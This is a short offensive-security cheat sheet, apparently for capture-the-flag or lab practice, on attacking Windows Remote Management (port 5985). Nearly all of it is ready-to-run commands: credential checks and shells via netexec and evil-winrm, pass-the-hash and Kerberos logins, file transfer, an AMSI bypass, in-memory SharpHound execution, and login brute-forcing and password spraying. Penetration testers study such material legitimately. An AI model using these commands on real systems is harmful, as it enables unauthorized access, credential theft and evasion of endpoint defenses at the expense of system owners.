# ⚡ Port 5985 — WinRM is Open

> WinRM (Windows Remote Management) — if you have valid credentials, you get a PowerShell shell.

---

## Step 1: Check Access with Credentials
```bash
netexec winrm <TARGET> -u '<USER>' -p '<PASS>'
# Look for (Pwn3d!) = admin access
```

## Step 2: Connect
```bash
evil-winrm -i <TARGET> -u '<USER>' -p '<PASS>'

# With NTLM hash
evil-winrm -i <TARGET> -u '<USER>' -H '<NTLM_HASH>'

# With Kerberos ticket
evil-winrm -i <TARGET> -r <DOMAIN>
```

## Step 3: Useful Evil-WinRM Commands
```powershell
# Upload/Download files
upload /path/to/local/file.exe C:\Temp\file.exe
download C:\Users\Administrator\Desktop\flag.txt

# Load PowerShell scripts
Bypass-4MSI
menu  # Shows available commands

# Run .NET assemblies in memory
Invoke-Binary /path/to/SharpHound.exe
```

## Step 4: Brute Force
```bash
netexec winrm <TARGET> -u users.txt -p passwords.txt
```

## Step 5: Spray Discovered Creds
```bash
# Try every username/password combo you've found
netexec winrm <TARGET> -u users.txt -p passwords.txt --continue-on-success
```

> 📖 **Tip:** WinRM requires the user to be in the **Remote Management Users** group or be an admin.
